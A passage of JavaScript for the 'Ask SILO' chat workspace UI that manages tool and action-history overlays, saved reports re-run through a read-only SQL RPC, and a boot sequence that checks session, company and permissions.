      value: list.length === 1 ? list[0].becomes : null,
      value_label: list.length === 1 ? list[0].becomes : null,
      records: list.map((t) => ({ record: t.label, becomes: t.becomes })),
    };
  }

  function openHistoryModal() {
    el('historyBackdrop').classList.add('open');
    loadActionHistory();
  }
  function closeHistoryModal() {
    el('historyBackdrop').classList.remove('open');
  }

  // ── Tools SILO can use ────────────────────────────────────────────────
  // The connected servers and the directory, in one overlay on this page.
  // The module is shared with Integrations, which borrows only its sign-in
  // for the actions add-on on a native integration's row.
  let _mcp = null;

  async function mountTools() {
    if (!window.SiloMcpConnect) return;
    _mcp = window.SiloMcpConnect({
      db: sb,
      host: el('mcpHost'),
      setStatus: (msg, kind, ms) => setStatus(msg, kind === 'neg' ? 'error' : 'ok', ms || 4000),
    });
    // mount() answers false where this workspace is not switched on, and the
    // button stays hidden: nobody is offered a door that is not there.
    const on = await _mcp.mount();
    if (on) el('btnTools').hidden = false;
    // Another page's "Connect Gmail" lands here with ?tools=1: open the
    // overlay it meant, once, and drop the parameter so a refresh does not.
    try {
      const u = new URL(location.href);
      if (!hosted && u.searchParams.get('tools') === '1') {
        u.searchParams.delete('tools');
        history.replaceState(null, '', u.pathname + u.search + u.hash);
        if (on) openToolsModal();
      }
    } catch { /* the page works without it */ }
    // The history is a list of actions, so it appears for a workspace that
    // has actions at all and nowhere else.
    if (on) el('btnHistory').hidden = false;
  }

  function openToolsModal() {
    el('mcpBackdrop').classList.add('open');
    if (_mcp) _mcp.refresh();
  }
  function closeToolsModal() {
    el('mcpBackdrop').classList.remove('open');
  }

  el('btnTools').addEventListener('click', openToolsModal);
  el('btnHistory').addEventListener('click', openHistoryModal);
  el('historyBackdrop').addEventListener('click', (e) => {
    if (e.target.id === 'historyBackdrop' || e.target.closest('#btnCloseHistory')) { closeHistoryModal(); return; }
    const undo = e.target.closest('[data-hist-undo]');
    if (undo) { undoAction(undo.dataset.histUndo); return; }
    const app = e.target.closest('[data-hist-app]');
    if (app) {
      _histFilter.via = _histFilter.via === app.dataset.histApp ? null : app.dataset.histApp;
      renderHistory();
      return;
    }
    const clear = e.target.closest('[data-hist-clear]');
    if (clear) { _histFilter.mine = false; _histFilter.failed = false; _histFilter.via = null; renderHistory(); return; }
    const toggle = e.target.closest('[data-hist-toggle]');
    if (toggle) {
      const key = toggle.dataset.histToggle;
      // The window is read by the database, so changing it is a new read; the
      // other two filters are over rows already in hand.
      if (key === 'days') { _histFilter.days = _histFilter.days ? 0 : 30; loadActionHistory(); return; }
      _histFilter[key] = !_histFilter[key];
      renderHistory();
    }
  });
  el('mcpBackdrop').addEventListener('click', (e) => {
    if (e.target.id === 'mcpBackdrop' || e.target.closest('#btnCloseTools')) closeToolsModal();
  });

  el('btnNotes').addEventListener('click', openNotesModal);
  el('notesBackdrop').addEventListener('click', (e) => {
    if (e.target.id === 'notesBackdrop' || e.target.closest('#btnCloseNotes')) { closeNotesModal(); return; }
    if (e.target.closest('#btnAddNote')) { addNote(); return; }
    const delBtn = e.target.closest('.ac-note-delete');
    if (delBtn) {
      const id = delBtn.closest('.ac-note-item')?.dataset.id;
      if (id && confirm('Remove this from Ask SILO\'s training?')) deleteNote(id);
    }
  });
  el('notesBackdrop').addEventListener('change', (e) => {
    if (e.target.id !== 'newNoteCategory') return;
    const wrap = el('newNoteUntilWrap');
    if (wrap) wrap.hidden = e.target.value !== 'strategy';
  });
  window.addEventListener('keydown', (e) => {
    if ((!hosted || !root.closest('[hidden]')) && e.key === 'Escape') { closeNotesModal(); closeSavedModal(); closeToolsModal(); closeHistoryModal(); }
  });

  // ── Saved reports modal ───────────────────────────────────────────────
  // List → detail → refresh. Refresh re-executes the report's stored SQL
  // through chat_run_readonly_query (the same RLS-scoped RPC the chat
  // uses) and renders the fresh rows as tables — no LLM call involved.
  let savedReportsCache = [];

  async function openSavedModal() {
    savedFilter = '';
    el('savedBackdrop').classList.add('open');
    el('savedBody').innerHTML = `<div class="ac-notes-empty">Loading…</div>`;
    // source='ask_silo' only. The saved-report table became the generic
    // report layer in 20260828130000 -- it now also holds central 'system'
    // definitions (global, company_entity_id null) and hand-defined
    // 'manual' ones. This modal is "answers you pinned from chat", so it
    // must keep showing exactly that; without the filter a system report
    // would appear here as something the user had saved, which it is not.
    // Dashboards (/v3/) deliberately do NOT filter -- there, every source
    // is a legitimate widget input.
    const { data, error } = await sb
      .from('silo_chat_saved_reports_v')
      .select('id, title, question, answer, queries_run, parameters, created_by, created_by_name, created_at, visibility, source')
      .eq('source', 'ask_silo')
      .is('archived_at', null)
      .order('created_at', { ascending: false });
    if (error) {
      el('savedBody').innerHTML = `<div class="ac-notes-empty">Couldn't load reports: ${esc(error.message)}</div>`;
      return;
    }
    savedReportsCache = data || [];
    renderSavedList();
  }
  function closeSavedModal() {
    el('savedBackdrop').classList.remove('open');
  }

  // Free-text filter over the saved list. Kept in module scope (not read
  // off the DOM at render time) because re-rendering replaces the input,
  // which would otherwise lose what was typed on every keystroke.
  let savedFilter = '';

  // Strip markdown well enough for a one-line preview. Not a parser -- the
  // detail view still renders properly via marked/DOMPurify; this only has
  // to make a card readable at a glance.
  function reportSnippet(r) {
    const raw = String(r.answer || r.question || '');
    return raw
      .replace(/```[\s\S]*?```/g, ' ')
      .replace(/^\s*\|.*$/gm, ' ')
      .replace(/[#>*_`~-]+/g, ' ')
      .replace(/\s+/g, ' ')
      .trim();
  }

  function renderSavedList() {
    if (!savedReportsCache.length) {
      el('savedBody').innerHTML = `<div class="ac-notes-empty">Nothing saved yet — ask a question, then hit "Save report" under the answer.</div>`;
      return;
    }
    const q = savedFilter.trim().toLowerCase();
    const match = r => !q
      || String(r.title || '').toLowerCase().includes(q)
      || String(r.question || '').toLowerCase().includes(q)
      || String(r.answer || '').toLowerCase().includes(q);

    // RLS already hides other people's private reports, so "My reports"
    // here is exactly the caller's own private ones.
    const visible = savedReportsCache.filter(match);
    const mine = visible.filter(r => r.visibility === 'private');
    const company = visible.filter(r => r.visibility !== 'private');

    const cardHtml = r => {
      const snippet = reportSnippet(r);
      const nQueries = (r.queries_run || []).length;
      return `
      <button type="button" class="ac-report-card" data-id="${esc(r.id)}">
        <span class="ac-report-card-title">${esc(r.title)}</span>
        ${snippet ? `<span class="ac-report-snippet">${esc(snippet)}</span>` : ''}
        <span class="ac-report-card-foot">
          ${r.visibility === 'private' ? `<span class="ac-pill ac-pill--private">Only you</span>` : `<span class="ac-pill">Company</span>`}
          ${nQueries ? `<span class="ac-pill">${nQueries} quer${nQueries === 1 ? 'y' : 'ies'}</span>` : ''}
          <span class="ac-report-item-meta">${esc(r.created_by_name || 'Unknown')} · ${new Date(r.created_at).toLocaleDateString()}</span>
        </span>
      </button>`;
    };
    const section = (label, rows) => rows.length
      ? `<div class="ac-report-section">${esc(label)}</div><div class="ac-report-grid">${rows.map(cardHtml).join('')}</div>`
      : '';

    const toolbar = `
      <div class="ac-report-toolbar">
        <input type="search" class="ac-report-search" id="savedSearch"
               placeholder="Filter saved reports…" value="${esc(savedFilter)}" />
        <span class="ac-report-count">${visible.length} of ${savedReportsCache.length}</span>
      </div>`;

    const body = (mine.length || company.length)
      ? section('My reports', mine) + section('Company reports', company)
      : `<div class="ac-notes-empty">No saved report matches “${esc(savedFilter)}”.</div>`;

    el('savedBody').innerHTML = toolbar + body;

    // Re-focus and restore the caret after the re-render, so typing in the
    // filter feels continuous rather than losing focus every character.
    const input = el('savedSearch');
    if (input && savedFilter) {
      input.focus();
      input.setSelectionRange(input.value.length, input.value.length);
    }
  }

  function renderSavedDetail(r) {
    const answerHtml = (window.marked && window.DOMPurify)
      ? window.DOMPurify.sanitize(window.marked.parse(r.answer ?? ''), ANSWER_PURIFY)
      : esc(r.answer);
    const queries = r.queries_run || [];
    el('savedBody').innerHTML = `
      <button type="button" class="ac-report-back" data-id="${esc(r.id)}">← All reports</button>
      <div>
        <div class="ac-report-item-title">${esc(r.title)}</div>
        <div class="ac-report-item-meta">${esc(r.created_by_name || 'Unknown')} · saved ${new Date(r.created_at).toLocaleDateString()} · ${r.visibility === 'private' ? 'My reports (only you)' : 'Company reports'}</div>
      </div>
      <div class="ac-report-question">“${esc(r.question)}”</div>
      <div class="ac-report-answer">${answerHtml}</div>
      <div class="ac-report-freshness">Answer text is a snapshot from when this was saved — "Refresh data" below re-runs the saved queries against live data.</div>
      <div class="ac-report-actions">
        <button type="button" class="bcn-btn bcn-btn--primary" id="btnRerunReport" data-id="${esc(r.id)}" ${queries.length ? '' : 'disabled'}>Refresh data (${queries.length} quer${queries.length === 1 ? 'y' : 'ies'})</button>
      </div>
      <div id="rerunResults" class="ac-rerun-block"></div>`;
  }

  function rowsToTableHtml(rows) {
    if (!Array.isArray(rows) || !rows.length) return `<div class="ac-rerun-note">0 rows</div>`;
    const cols = Object.keys(rows[0]);
    const shown = rows.slice(0, 100);
    const body = shown.map(row =>
      `<tr>${cols.map(c => `<td>${esc(row[c] === null ? '' : row[c])}</td>`).join('')}</tr>`).join('');
    const truncNote = rows.length > shown.length
      ? `<div class="ac-rerun-note">Showing first ${shown.length} of ${rows.length} rows</div>` : '';
    return `<div class="ac-rerun-table-wrap"><table class="ac-rerun-table">
      <thead><tr>${cols.map(c => `<th>${esc(c)}</th>`).join('')}</tr></thead>
      <tbody>${body}</tbody></table></div>${truncNote}`;
  }

  async function rerunReport(r, btn) {
    btn.disabled = true;
    const out = el('rerunResults');
    out.innerHTML = `<div class="ac-rerun-note">Running ${r.queries_run.length} quer${r.queries_run.length === 1 ? 'y' : 'ies'}…</div>`;
    const blocks = [];
    // A report saved with an adjustable window stores {{tokens}}, not dates.
    // Resolving them here, through the same typed substitution v3 uses, is
    // what makes Refresh data report TODAY's window rather than failing on
    // unresolved braces. A report with no declarations is passed through
    // untouched, so nothing changes for anything saved before this.
    const decls = Array.isArray(r.parameters) ? r.parameters : [];
    for (const raw of r.queries_run) {
      const P = window.SiloReportParams;
      const sub = (decls.length && P) ? P.substitute(raw, decls, {}) : { sql: raw };
      const q = sub.sql;
      const sqlToggle = `<details class="ac-rerun-sql"><summary>SQL</summary><pre>${esc(q || raw)}</pre></details>`;
      // A substitution error never reaches the database: say what could not
      // be resolved rather than sending braces to Postgres.
      if (sub.error) {
        blocks.push(`${sqlToggle}<div class="ac-rerun-error">${esc(sub.error)}</div>`);
        out.innerHTML = blocks.join('');
        continue;
      }
      try {
        const { data: rows, error } = await sb.rpc('chat_run_readonly_query', { query: q });
        blocks.push(error
          ? `${sqlToggle}<div class="ac-rerun-error">${esc(error.message)} — the schema may have changed since this was saved.</div>`
          : `${sqlToggle}${rowsToTableHtml(rows)}`);
      } catch (err) {
        blocks.push(`${sqlToggle}<div class="ac-rerun-error">${esc(err.message)}</div>`);
      }
      out.innerHTML = blocks.join('');
    }
    out.innerHTML = `<div class="ac-rerun-note">Live results as of ${new Date().toLocaleString()}</div>` + blocks.join('');
    btn.disabled = false;
  }

  el('btnSaved').addEventListener('click', openSavedModal);
  el('savedBackdrop').addEventListener('click', (e) => {
    if (e.target.id === 'savedBackdrop' || e.target.closest('#btnCloseSaved')) { closeSavedModal(); return; }
    if (e.target.closest('.ac-report-back')) { renderSavedList(); return; }
    const rerunBtn = e.target.closest('#btnRerunReport');
    if (rerunBtn) {
      const r = savedReportsCache.find(x => x.id === rerunBtn.dataset.id);
      if (r) rerunReport(r, rerunBtn);
      return;
    }
    const item = e.target.closest('.ac-report-card');
    if (item) {
      const r = savedReportsCache.find(x => x.id === item.dataset.id);
      if (r) renderSavedDetail(r);
    }
  });

  // Delegated because renderSavedList replaces the input on every keystroke;
  // a listener bound directly to the element would die with the first render.
  el('savedBackdrop').addEventListener('input', (e) => {
    if (e.target.id !== 'savedSearch') return;
    savedFilter = e.target.value;
    renderSavedList();
  });

  async function boot() {
    const sessRes = await sb.auth.getSession();
    if (!sessRes?.data?.session) { if (hosted) throw new Error('Sign in again to use Ask SILO.'); window.location.href = (window.__SILO_CONFIG__?.loginUrl?.() || '/pages/login.html'); return; }
    session = sessRes.data.session;
    const user = session.user;

    // Establish WHO and WHICH COMPANY before anything is restored or sent.
    // ensureActiveCompany() rather than a bare getActiveCompany(): this page is
    // routinely opened from a bookmark or a deep link, which skips login.html
    // entirely, so the per-tab cache is empty while the user is fully signed
    // in -- and a null company here would file the conversation under a
    // different key than the same user gets after going through login.
    const co = await window.__SILO_CONFIG__?.ensureActiveCompany?.(sb) || null;
    if (hosted && (!co?.id || co.id !== options.companyId)) {
      throw new Error('The workspace changed. Reload Today before using Ask SILO.');
    }
    identity = { userId: user.id, companyId: co?.id || null };
    purgeForeignConversations();

    // Fails closed: an error, a null, or anything that is not exactly true
    // leaves actions off for this workspace.
    try {
      const { data: enabled, error: gateError } = await sb.rpc('silo_actions_enabled', {});
      actionsEnabled = !gateError && enabled === true;
    } catch { actionsEnabled = false; }
    applyAttachmentMode();
    // The Tools overlay, after the same gate: its button appears only where
    // this workspace may act outside SILO at all.
    mountTools();
    // What each capability offers to change on SILO's own record, read once.
    // It is only ever used after a successful write, so a failed read costs
    // the question and nothing else.
    if (actionsEnabled) await loadFollowUps();
    // Offered, not required: a strip that cannot be read simply does not
    // appear, and typing the same request still works.
    loadWaitingWork();

    const { data: profile } = await sb.from('profiles').select('name, email, role').eq('id', user.id).single();
    // Same lightweight profile-role check review-templates.html uses for its
    // exec-only gate, OR a dedicated silo_chat_managers grant (backend.html
    // "Ask SILO access" button) -- either way this is UX only, the real
    // boundary is silo_chat_notes' RLS (can_manage_silo_notes()). The RLS
    // select policy on silo_chat_managers lets a user see their own row
    // even if they're not exec/owner, so this self-check works for them.
    isExecOrOwner = ['owner', 'executive'].includes(String(profile?.role || '').toLowerCase());
    canManageNotes = isExecOrOwner;
    if (!canManageNotes) {
      const { data: grant } = await sb.from('silo_chat_managers').select('id').eq('user_id', user.id).maybeSingle();
      canManageNotes = !!grant;
    }

    if (!hosted && window.SiloChrome) {
      window.SiloChrome.mount({
        appEl: '#silo-app',
        active: 'reports/silo-chat',
        user: { email: profile?.email || user.email, role: profile?.role },
        crumbs: ['Ask SILO'],
        supabaseClient: sb,
      });
    }
    // Before any restored answer renders, so it knows whether to include costs.
    // Bounded: a slow summary never holds the page up for more than a moment.
    await Promise.race([refreshCreditPill(), new Promise((resolve) => setTimeout(resolve, 1500))]);

    // Product Concepts shipped to everyone 2026-09-30 -- the RLS boundary on
    // product_concepts is what was ever real here; this just restores the
    // mode alongside the thread it belongs to.
    try { setWorkflow(sessionStorage.getItem(scopeKey(WORKFLOW_KEY_PREFIX))); } catch {}

    // Arrived from the Product Concepts list via "Open in Ask SILO": bind
    // the composer to that concept so the first thing typed revises it
    // rather than being read as a brand-new idea. This is the same
    // mechanism the card's Revise action uses -- the id travels with the
    // message instead of relying on conversation the model may not have.
    const wantConcept = !hosted && new URLSearchParams(location.search).get('concept');
    if (wantConcept) {
      const { data: c } = await sb.from('product_concepts_v')
        .select('id, title').eq('id', wantConcept).maybeSingle();
      if (c) {
        pendingConceptId = c.id;
        el('input').placeholder = `Describe the change to "${c.title}"…`;
        setStatus(`Working on "${c.title}". Your next message revises it — press Esc to cancel.`, 'info');
      }
    }

    restoreHistoryFromSession();
    if (!history.length) mountEmptyState();

    // Arrived from another page with a question ready (SEO Studio's "Draft
    // improvements with Ask SILO"): put it in the composer and STOP. Nothing
    // is sent until the person reads it and presses send -- a link must never
    // be able to spend a question, or ask one, on someone's behalf. The
    // parameter is removed from the address bar so a reload does not refill it.
    const wantQuestion = !hosted && new URLSearchParams(location.search).get('q');
    if (wantQuestion && !el('input').value.trim()) {
      el('input').value = wantQuestion.slice(0, 4000);
      el('input').dispatchEvent(new Event('input', { bubbles: true }));
      setStatus('Question ready from the page you came from. Read it, edit it if you like, then send.', 'info', 6000);
      // window.history, explicitly: this page's own `history` is the chat
      // transcript array, which shadows the browser's.
      try {
        const u = new URL(location.href);
        u.searchParams.delete('q');
        window.history.replaceState(null, '', u.pathname + u.search + u.hash);
      } catch {}
    }
    if (!hosted || !root.closest('[hidden]')) el('input').focus();

    // LAST, and not awaited: a question that was still running when this page
    // went away. Last because everything above has to be on screen first --
    // the restored conversation, the chrome, the composer -- and not awaited
    // because it can sit polling for minutes, and boot() must not.
    // Always taken, so a kept question never outlives the visit it was for.
    const afterSignIn = takeSignInResume();
    if (restoredPending) {
      const pending = restoredPending;
      restoredPending = null;
      resumePendingAnswer(pending);
    } else if (afterSignIn) {
      // Back from signing in: the offer is spent, and the question the person
      // already asked goes up again without being retyped.
      root.querySelectorAll('#log [data-sign-in-card]').forEach((node) => node.remove());
      sendMessage(afterSignIn);
    }
  }


    const mounted = boot().then(() => ({
      focus() { el('input')?.focus(); },
      prefill(question) {
        const input = el('input');
        if (!input || !question || input.value.trim()) return false;
        input.value = String(question).slice(0, 4000);
        input.dispatchEvent(new Event('input', { bubbles: true }));
        return true;
      },
    }));
    instances.set(root, mounted);
    return mounted;
  }

  global.SiloChatWorkspace = { mount };
})(window);
